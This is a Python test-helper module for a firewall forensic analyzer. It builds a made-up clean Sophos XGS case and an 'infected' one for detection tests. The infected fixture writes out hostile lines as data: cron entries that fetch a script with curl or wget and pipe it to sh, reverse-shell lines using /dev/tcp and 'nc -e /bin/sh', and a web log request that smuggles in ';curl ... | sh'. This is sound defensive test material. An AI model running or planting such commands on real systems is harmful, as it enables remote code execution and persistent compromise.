"""Shared test helpers: import paths, a temp folder per test class, made-up cases, running the tools."""
import copy
import json
import os
import pty
import select
import shutil
import subprocess
import sys
import tempfile
import termios
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
for _p in (ROOT, HERE):
    if _p not in sys.path:
        sys.path.insert(0, _p)

ANALYZER = os.path.join(ROOT, "xgs_analyzer.py")
FORENSIC = os.path.join(ROOT, "xgs_forensic.sh")
RULES = os.path.join(ROOT, "rules", "xgs_threats.yar")
IOCS = os.path.join(ROOT, "iocs", "xgs_threats.stix2")


def run_cli(*args, timeout=300):
    """xgs_analyzer.py ARGS... -> (exit code, stdout, stderr)"""
    p = subprocess.run([sys.executable, "-I", ANALYZER] + [str(a) for a in args],
                       stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True, timeout=timeout)
    return p.returncode, p.stdout, p.stderr


def load_result(out_dir):
    with open(os.path.join(out_dir, "findings.json"), encoding="utf-8") as fh:
        return json.load(fh)


def rules_of(result, min_severity="INFO"):
    order = ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]
    lim = order.index(min_severity)
    return {f["rule"] for f in result["findings"] if order.index(f["severity"]) <= lim}


def titles(result, rule):
    return [f["title"] for f in result["findings"] if f["rule"] == rule]


class TempCase(unittest.TestCase):
    """A temp folder shared by the tests of one class (removed afterwards)."""

    tmp = ""

    @classmethod
    def setUpClass(cls):
        cls.tmp = os.path.realpath(tempfile.mkdtemp(prefix="xfa_test_"))
        cls.addClassCleanup(cls.remove, cls.tmp)        # also runs when the setup of a class fails

    @staticmethod
    def remove(folder):
        # finalized cases are read-only: restore write access before removing
        for d, dirs, files in os.walk(folder):
            for n in dirs + files:
                try:
                    if not os.path.islink(os.path.join(d, n)):
                        os.chmod(os.path.join(d, n), 0o700)
                except OSError:
                    pass
        shutil.rmtree(folder, ignore_errors=True)


def write_case(folder, sections, info=None, session=None, extra=None):
    """A case folder from {section: text}; extra: {path in the case: text or bytes}"""
    rows = ["section\tbytes\texit_code\ttransfer"]
    for name, text in sections.items():
        rel = name if "." in name else name + ".txt"
        p = os.path.join(folder, "collected", rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as fh:
            fh.write(text if isinstance(text, str) else "\n".join(text) + "\n")
        rows.append("%s\t%d\t0\tok" % (rel, os.path.getsize(p)))
    files = {"collected/sections.tsv": "\n".join(rows) + "\n",
             "case_info.txt": "".join("%s: %s\n" % kv for kv in dict({"mode": "live", "host_utc": "2025-12-25T08:00:30Z"}, **(info or {})).items()),
             "session.json": json.dumps(session if session is not None else {"prompt": "XGS2100_RL01_SFOS 23.0.1 MR-1-Build612# ", "status": "complete"})}
    files.update(extra or {})
    for rel, data in files.items():
        p = os.path.join(folder, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data if isinstance(data, bytes) else data.encode("utf-8"))
    return folder


def analyze(folder, *args):
    """Analyze a case folder in a separate process; returns (result, exit code)."""
    out = folder + "_out"
    rc, _, err = run_cli("analyze", folder, "--out", out, "--quiet", *args)
    if not os.path.isfile(os.path.join(out, "findings.json")):
        raise AssertionError("the analyzer wrote no result: " + err)
    return load_result(out), rc


# ---------------------------------------------------------------------- a made-up normal firewall
def proc(pid, ppid, exe, comm, cmdline, start=300, root="/", uid=0):
    return "\t".join(str(x) for x in (pid, ppid, uid, "S", start, 1, exe, "/", root, comm, cmdline))


def tcp(local, remote, state, inode, uid=0):
    return "   0: %s %s %s 00000000:00000000 00:00000000 00000000 %5d        0 %d 1" % (local, remote, state, uid, inode)


OLD = 1736500000        # 2025-01-10
NEW = 1766600000        # 2025-12-24
KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI" + "B" * 43
MODULES = ["ext4", "nf_conntrack", "xt_mark", "e1000e", "tun"]


def f_line(path, mode="755", uid=0, size=1000, mtime=OLD, kind="regular file"):
    return "%s|%s|0|%d|%d|%d|%s|%s" % (mode, uid, size, mtime, mtime, kind, path)


def clean():
    """Sections of a firewall with nothing wrong. A list is one line per item, so that a test can append."""
    files = ["/bin/busybox", "/bin/sh", "/usr/sbin/sshd", "/usr/bin/httpd"] + ["/scripts/part%02d.sh" % i for i in range(60)] + \
        ["/usr/lib/lib%02d.so" % i for i in range(30)]
    procs = [proc(1, 0, "/sbin/init", "init", "init", 1), proc(2, 0, "", "kthreadd", "", 1), proc(9, 2, "", "kworker/0:1", "", 2),
             proc(700, 1, "/usr/sbin/sshd", "sshd", "/usr/sbin/sshd -f /etc/ssh/sshd_config"), proc(710, 1, "/usr/bin/httpd", "httpd", "/usr/bin/httpd -k start"),
             proc(720, 1, "/bin/busybox", "udhcpc", "udhcpc -i Port2"), proc(730, 1, "/bin/busybox", "ntpd", "/bin/ntpd -l"),
             proc(740, 1, "/usr/bin/java", "java", "/usr/bin/java -jar /usr/share/jetty/start.jar"), proc(900, 1, "/bin/busybox", "sh", "sh /scripts/part01.sh")]
    pids = [p.split("\t")[0] for p in procs]
    return {
        "device/collector": ["collector=1.1.0", "mode=full", "uid=0", "stat_format=1"],
        "device/time_start": ["2025-12-25T08:00:00Z", "Thu Dec 25 09:00:00 CET 2025", "864000.00 1000"],
        "device/uname": ["Linux localhost 5.15.0 #1 SMP x86_64 GNU/Linux"],
        "device/hardware": ["processors: 4", "pci 0000:00:1f.2 id=0x8086:0xa102 class=0x010601 driver=ahci", "tpm pcr=0 sha256=" + "a" * 64],
        "proc/ps_before": ["  PID USER       VSZ STAT COMMAND"] + ["%5s root      1000 S    x" % p for p in pids],
        "proc/ps_after": ["  PID USER       VSZ STAT COMMAND"] + ["%5s root      1000 S    x" % p for p in pids],
        "proc/processes": ["pid\tppid\tuid\tstate\tstart\tthreads\texe\tcwd\troot\tcomm\tcmdline"] + procs,
        "proc/hidden": ["# pid_max=32768 checked=32768"],
        "proc/fds": ["700\t3\tsocket:[7001]", "710\t4\tsocket:[7101]", "720\t0\tsocket:[7201]", "720\t5\tsocket:[7202]", "730\t3\tsocket:[7301]", "740\t9\tsocket:[7401]"],
        "proc/ld_env": ["710\tLD_LIBRARY_PATH=/usr/lib"],
        "proc/maps": ["F\t/usr/lib/lib01.so\t4\t700,710,740,900", "A\t740\t12"],
        "proc/ssh_maps": ["==> /proc/700/maps <==", "7f00-7f01 r-xp 00000000 08:02 11 /usr/sbin/sshd", "7f02-7f03 r-xp 00000000 08:02 12 /usr/lib/lib01.so"],
        "net/proc_net": ["==> /proc/net/tcp <==", "  sl  local_address rem_address   st", tcp("00000000:0016", "00000000:0000", "0A", 7001),
                         tcp("0100007F:115C", "00000000:0000", "0A", 7101), tcp("0A01A8C0:0016", "1401A8C0:C42E", "01", 7002),
                         "==> /proc/net/udp <==", "  sl  local_address rem_address   st", tcp("00000000:0044", "00000000:0000", "07", 7201), tcp("00000000:007B", "00000000:0000", "07", 7301),
                         "==> /proc/net/packet <==", "sk       RefCnt Type Proto  Iface R Rmem   User   Inode", "ffff 3 3 0800 2 1 0 0 7202",
                         "==> /proc/net/unix <==", "Num       RefCount Protocol Flags    Type St Inode Path", "ffff: 00000002 00000000 00010000 0001 01 7401 /tmp/.s.PGSQL.5432"],
        "net/netstat": ["tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      700/sshd"],
        "net/ip": ["--- ip addr", "1: lo: <LOOPBACK,UP>"],
        "net/resolver": ["==> /etc/hosts <==", "127.0.0.1 localhost", ""],
        "kernel/modules": ["%s 16384 1 - Live 0x0000000000000000" % m for m in MODULES],
        "kernel/sys_module": ["%s\tlive\t" % m for m in MODULES],
        "kernel/module_files": ["/lib/modules/5.15.0/%s.ko" % m.replace("_", "-") for m in MODULES],
        "kernel/params": ["tainted=0", "core_pattern=core", "modprobe=/sbin/modprobe"],
        "boot/dmi": ["sys_vendor=Sophos", "product_name=XGS2100", "product_serial=X21000TESTTEST1", "bios_vendor=AMI", "bios_version=1.10", "bios_date=03/14/2024"],
        "boot/efi": ["boot=uefi", "var SecureBoot-8be4df61-93ca-11d2-aa0d-00e098032b8c 0600000000", "name PK-8be4df61-93ca-11d2-aa0d-00e098032b8c " + "b" * 64],
        "boot/disks": ["disk name=sda sectors=65536 lbs=512 removable=0 ro=0 bus=internal model=TEST SSD"],
        "boot/usb": ["usb port=usb1 id=1d6b:0002 classes=09 maker=Linux name=xHCI serial=0"],
        "access/accounts": ["==> /etc/passwd <==", "root:x:0:0:root:/root:/bin/sh", "admin:x:0:0:admin:/home/admin:/bin/menu", "nobody:x:65534:65534:nobody:/:/bin/false", ""],
        "access/password_state": ["root\tlocked\t19000", "admin\tset\t19000", "nobody\tlocked\t19000"],
        "access/ssh_config": ["==> /etc/ssh/sshd_config <==", "PermitRootLogin no", "AuthorizedKeysFile .ssh/authorized_keys", ""],
        "access/ssh_keys": ["file -rw------- 1 0 0 100 Jan 10 2025 /home/admin/.ssh/authorized_keys", "==> /home/admin/.ssh/authorized_keys <==", KEY + " admin@pc"],
        "access/profiles": ["==> /etc/profile <==", "export PATH=/bin:/usr/bin", ""],
        "access/shell_history": [""],
        "persist/cron": ["--- crontab -l", "0 3 * * * /scripts/part01.sh >/dev/null 2>&1", "==> /var/spool/cron/crontabs/root <==", "0 3 * * * /scripts/part01.sh >/dev/null 2>&1", ""],
        "persist/init": ["==> /etc/inittab <==", "::sysinit:/etc/init.d/rcS", "", "--- init.d", "-rwxr-xr-x 1 0 0 100 Jan 10 2025 rcS"],
        "persist/preload": ["--- scripts that mention LD_PRELOAD", "/scripts/part02.sh:3:LD_PRELOAD=/usr/lib/lib02.so /usr/bin/httpd"],
        "sophos/showfw": ["--- showfw", "SFOS 23.0.1 MR-1-Build612", "--- showfw -g", ""],
        "sophos/services": ["postgres             RUNNING", "red                  UNTOUCHED"],
        "sophos/db_checks": ["--- telemetry post_MI", "", "--- CCCAdminIP", "127.0.0.1", "--- ha_aux_traffic", "0", "--- tables", "tbluser"],
        "sophos/db_accounts": ["--- tbladminuser (userid,username)", "3|admin"],
        "sophos/hotfix_files": ["present /conf/nest_hotfix_status = 340", "absent /static/up_mode_json_stamp"],
        "files/list": [f_line(p) for p in files] + [f_line("/tmp/.s.PGSQL.5432", "777", kind="socket", size=0), f_line("/var/tslog/syslog.log", "644", mtime=NEW)],
        "files/sha256": ["%064x  %s" % (i + 1, p) for i, p in enumerate(files)],
        "files/types": ["elf\t/bin/busybox", "elf\t/usr/sbin/sshd", "elf\t/usr/bin/httpd"] + ["script:/bin/sh\t" + p for p in files if p.endswith(".sh")] + ["elf\t" + p for p in files if p.endswith(".so")],
        "files/suid": [f_line("/bin/ping", "4755")],
        "files/odd_names": [],
        "logs/listing": ["# /var/tslog", "-rw-r--r-- 1 0 0 100 Dec 25 09:00 syslog.log"],
        "logs/syslog.log": ["Dec 24 10:00:00 fw kernel: started"],
        "logs/sshd.log": ["Dec 24 10:01:00 fw sshd[700]: Accepted password for admin from 192.168.1.20 port 50222 ssh2"],
    }


def infected():
    """The same firewall with one trace for every rule. All of it is text: names, numbers and log lines."""
    s = copy.deepcopy(clean())

    def add(section, *lines):
        s[section] += list(lines)
    add("proc/processes",
        proc(801, 1, "/memfd:x (deleted)", "x", "x"), proc(802, 1, "/tmp/.d/y", "y", "/tmp/.d/y"), proc(803, 1, "/usr/bin/httpd2 (deleted)", "httpd2", "httpd2"),
        proc(804, 1, "/usr/bin/httpd (deleted)", "httpd", "/usr/bin/httpd -k start"), proc(805, 1, "/usr/lib/.z", ".z", "/usr/lib/.z"),
        proc(806, 1, "/usr/bin/other", "kworker/1:2", "[kworker/1:2]"), proc(807, 1, "/usr/bin/snd_floppy", "snd_floppy", "snd_floppy"),
        proc(808, 1, "/bin/busybox", "sh", "sh -i"), proc(809, 1, "/bin/busybox", "nc", "nc -l -p 4445"), proc(810, 1, "/usr/bin/unlisted", "unlisted", "unlisted", 350))
    for sec in ("proc/ps_before", "proc/ps_after"):
        add(sec, *("%5d root 1 S x" % p for p in list(range(801, 810)) + [850]))
    add("proc/processes", proc(850, 1, "/bin/busybox", "sh", "sh", 86000000))
    add("proc/hidden", proc(666, 1, "/usr/bin/ghost", "ghost", "ghost"))
    add("proc/fds", "808\t0\tsocket:[8081]", "809\t3\tsocket:[8091]", "700\t7\tsocket:[7007]")
    add("proc/ld_env", "700\tLD_PRELOAD=/lib/libsophos.so")
    add("proc/maps", "F\t/lib/libsophos.so\t1\t700", "F\t/tmp/.d/hook.so\t1\t710")
    add("proc/ssh_maps", "7f04-7f05 r-xp 00000000 08:02 13 /opt/extra/hook.so")
    net = s["net/proc_net"]
    net[4:4] = [tcp("0100007F:270F", "0100007F:C001", "01", 8081), tcp("00000000:115D", "00000000:0000", "0A", 8091), tcp("00000000:1A0B", "00000000:0000", "0A", 9999),
                tcp("0A01A8C0:9C40", "2C37E52B:01BB", "01", 7101)]
    add("net/proc_net", "ffff: 00000002 00000000 00010000 0001 01 7007 /tmp/.sshd.ipc", "ffff: 00000002 00000000 00010000 0001 01 7008 /tmp/.other.sock",
        "==> /proc/net/raw <==", "  sl  local_address rem_address   st", tcp("00000000:0001", "00000000:0000", "07", 7007))
    add("net/netstat", "tcp        0      0 0.0.0.0:6667            0.0.0.0:*               LISTEN      -")
    add("net/resolver", "127.0.0.1 u2d.sophos.com")
    s["net/resolver"].remove("")
    add("kernel/modules", "snd_floppy 16384 0 - Live 0x0 (OF)", "nofile 16384 0 - Live 0x0")
    add("kernel/sys_module", "ghostmod\tlive\t")
    s["kernel/params"] = ["tainted=4097", "core_pattern=|/tmp/.d/core %p", "binfmt x: enabled interpreter /dev/shm/run flags:"]
    s["access/accounts"][3:3] = ["support:x:0:0::/root:/bin/sh", "cybersupport:x:1001:1001::/:/bin/sh"]
    add("access/password_state", "cybersupport\tEMPTY\t19000")
    add("access/ssh_keys", "==> /tmp/authorized_keys <==", KEY.replace("B" * 43, "C" * 43) + " x")
    s["access/ssh_config"][3] = "AuthorizedKeysFile /tmp/authorized_keys"
    add("access/shell_history", "==> /root/.ash_history <==", "rm -f /log/syslog.log")
    add("sophos/db_accounts", "9|cybersupport")
    s["persist/cron"][-1:] = ["*/5 * * * * curl -s http://192.0.2.7/a | sh", "*/5 * * * * /tmp/run.sh", "*/5 * * * * /usr/lib/.z --daemon",
                              "1 1 * * * wget http://192.0.2.7/a -O /tmp/a; chmod +x /tmp/a", "2 1 * * * echo PLACEHOLDER | base64 -d | sh"]
    add("persist/init", "==> /etc/rc.local <==", "exec 5<>/dev/tcp/HOST/99", "nc PLACEHOLDER -e /bin/sh", "mkfifo PLACEHOLDER; nc PLACEHOLDER", "python -c 'import socket # PLACEHOLDER'")
    add("persist/preload", "/scripts/part03.sh:2:LD_PRELOAD=/tmp/.d/hook.so /usr/bin/httpd")
    s["persist/preload"][0:0] = ["==> /etc/ld.so.preload <==", "/usr/lib/lib99.so"]
    s["sophos/db_checks"] = ["--- telemetry post_MI", "1|post_MI|x", "--- CCCAdminIP", "192.0.2.1;true", "--- ha_aux_traffic", "0"]
    s["sophos/showfw"][1] = "SFOS 21.0.0 GA-Build169"
    add("files/list", f_line("/lib/libsophos.so", mtime=NEW), f_line("/scripts/.part05.sh"), f_line("/tmp/tool"), f_line("/tmp/.h.sh"), f_line("/tmp/job.sh"),
        f_line("/usr/share/webconsole/x.jsp", "644", mtime=NEW))
    add("files/types", "elf\t/tmp/tool", "script:/bin/sh\t/tmp/.h.sh", "script:/bin/sh\t/tmp/job.sh", "script:/bin/sh\t/scripts/.part05.sh")
    add("files/sha256", "ec22c6e3537fcc0003bb73dd42f41ae077b2cb3ad9cdab295bca46dc91eac1e1  /usr/bin/found", "%064x  /home/.shell" % 2)
    add("files/suid", f_line("/home/.shell", "4755"), f_line("/var/x", "4755"))
    add("files/odd_names", "/dev/notadevice", "/usr/lib/.. /x")
    add("logs/listing", "lrwxrwxrwx 1 0 0 9 Dec 24 10:00 apache.log -> /dev/null")
    add("logs/syslog.log", "Dec 24 10:05:00 fw dns: query ragnarokfromasgard.com", "Dec 24 10:06:00 fw web: GET /x?a=%3Bcurl+http://192.0.2.7/a+%7C+sh")
    add("logs/sshd.log", "Dec 24 10:07:00 fw sshd[701]: Accepted publickey for admin from 8.8.4.4 port 50000 ssh2")
    return s


INFECTED_EXTRA = {
    "pulled/index.tsv": "file\tpath_on_firewall\treason\tsize\tmode\tuid\tmtime\thash_on_firewall\tsha256_of_copy\tstate\n"
                        "001_x\t/proc/801/exe\tprogram of a suspicious process\t9\t755\t0\t1\t6455de74ae15071fa98f18cdbc3148c967755e69df7dee747bc31d0387751162\t"
                        + "0" * 64 + "\tfirst 5 bytes only\n",
    "disk/partitions.tsv": "disk\tpartition\tstart\tbytes\tcontent\tin_tree\tnote\nsda\tsda9\t0\t100\tluks\tencrypted\tthe key is needed\n",
    "disk/raw_hits.tsv": "image\toffset\tvalue\tplace\ttext\nsda\t12345\tsophoswarehouse.com\tfree space of sda1\thttp://sophoswarehouse.com/x\n",
    "carved/index.tsv": "file\tdisk\toffset\tkind\tbytes\tsha256\tnote\nsda_1.elf\tsda\t4096\telf\t100\t736da16da96222d3dfbb864376cafd58239344b536c75841805c661f220072e5\t\n",
    "scans/yara_test.yar.txt": "XFA_HIGH_Test /usr/bin/found\n0x0:$a: x\n",
    "scans/clamav.txt": "/usr/bin/found: Unix.Test-1 FOUND\n",
}


# ---------------------------------------------------------------------- programs that need answers typed
MOCK = "%s '%s'" % (sys.executable, os.path.join(HERE, "mock_firewall.py"))
RELAY = "%s '%s'" % (sys.executable, os.path.join(HERE, "relay.py"))
PASSWORD = ("password:", b"test\r")


class Driven:
    """Run a program and type answers: steps are (text to wait for, keys to send). With terminal=True
    the program gets a terminal of its own, otherwise pipes."""

    def __init__(self, argv, steps=(PASSWORD,), env=None, terminal=False, timeout=240, on_tick=None):
        self.out, self.rc, begun = b"", None, time.monotonic()
        steps = list(steps)
        if terminal:
            near, far = pty.openpty()
            self.before = termios.tcgetattr(far)
        else:
            far_in, near = os.pipe()
            back, far = os.pipe()
        self.near = near
        self.p = subprocess.Popen([str(a) for a in argv], stdin=far if terminal else far_in, stdout=far, stderr=far, env=dict(os.environ, **(env or {})),
                                  start_new_session=True)
        if not terminal:
            os.close(far)
            os.close(far_in)
        end, seen, rd = time.monotonic() + timeout, 0, near if terminal else back
        while True:
            if on_tick:
                on_tick(self)
            if time.monotonic() > end:
                self.p.kill()
                self.out += b"\n[the test stopped it: time is up]\n"
                break
            if select.select([rd], [], [], 0.2)[0]:
                try:
                    data = os.read(rd, 65536)
                except OSError:
                    data = b""
                if not data:
                    break
                self.out += data
            elif terminal and self.p.poll() is not None:
                break
            while steps:
                want = steps[0][0].encode()
                i = self.out.find(want, seen)
                if i < 0:
                    break
                seen = i + len(want)
                os.write(near, steps.pop(0)[1])
        self.rc = self.p.wait()
        self.seconds = time.monotonic() - begun
        self.unsent = steps
        if terminal:
            self.after = termios.tcgetattr(far)
            os.close(far)
        else:
            os.close(back)
        os.close(near)
        self.text = self.out.decode("utf-8", "replace")
